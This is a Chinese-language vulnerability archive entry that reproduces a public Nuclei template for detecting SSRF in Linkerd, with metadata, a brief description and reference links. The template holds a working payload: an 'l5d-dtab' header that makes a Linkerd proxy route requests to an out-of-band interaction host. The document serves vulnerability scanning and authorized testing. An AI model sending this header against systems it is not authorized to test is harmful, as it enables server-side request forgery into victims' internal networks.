---
title: 'linkerd-ssrf-detection: Linkerd SSRF detection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: linkerd
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/linkerd-ssrf-detect.yaml
biupoc_url: https://poc.biu.life/ti/2ANf4Cva6UZaexG_psLKn2pU9Fy6ywfOpm35_swEL0QqYa5afMNxKsKIFPd1dAzXLrNJqpEo07DW4g
references:
- https://s4e.io/tools/linkerd-ssrf-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/profiles/recommended.yml
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei/issues/299
- https://github.com/projectdiscovery/nuclei/issues/2070
- https://github.com/projectdiscovery/nuclei-templates/issues/7401
---

# linkerd-ssrf-detection: Linkerd SSRF detection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2ANf4Cva6UZaexG_psLKn2pU9Fy6ywfOpm35_swEL0QqYa5afMNxKsKIFPd1dAzXLrNJqpEo07DW4g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：linkerd
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Linkerd is vulnerable to SSRF.

## PoC

```yaml
id: linkerd-ssrf-detection

info:
  name: Linkerd SSRF detection
  author: dudez
  severity: high
  description: Linkerd is vulnerable to SSRF.
  reference:
    - https://twitter.com/nirvana_msu/status/1084144955034165248
  metadata:
    max-request: 1
  tags: ssrf,linkerd,oast,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    headers:
      l5d-dtab: /svc/* => /$/inet/{{interactsh-url}}/443
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the HTTP Interaction
        words:
          - "http"
# digest: 4a0a00473045022100a6e196b917a9765a6a48351ff8a9dce5eaa2126ccdbd6e3f5b54fb6e3fc44cec02204d0c1db5075605998445b71aa610d392fdc3148e42a2581ed152c64b56d180b0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_linkerd-ssrf-detection-linkerd-ssrf-detection.yaml`](../../pocs/2025/2025_linkerd-ssrf-detection-linkerd-ssrf-detection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/linkerd-ssrf-detect.yaml
- https://s4e.io/tools/linkerd-ssrf-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/profiles/recommended.yml
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei/issues/299
- https://github.com/projectdiscovery/nuclei/issues/2070
- https://github.com/projectdiscovery/nuclei-templates/issues/7401
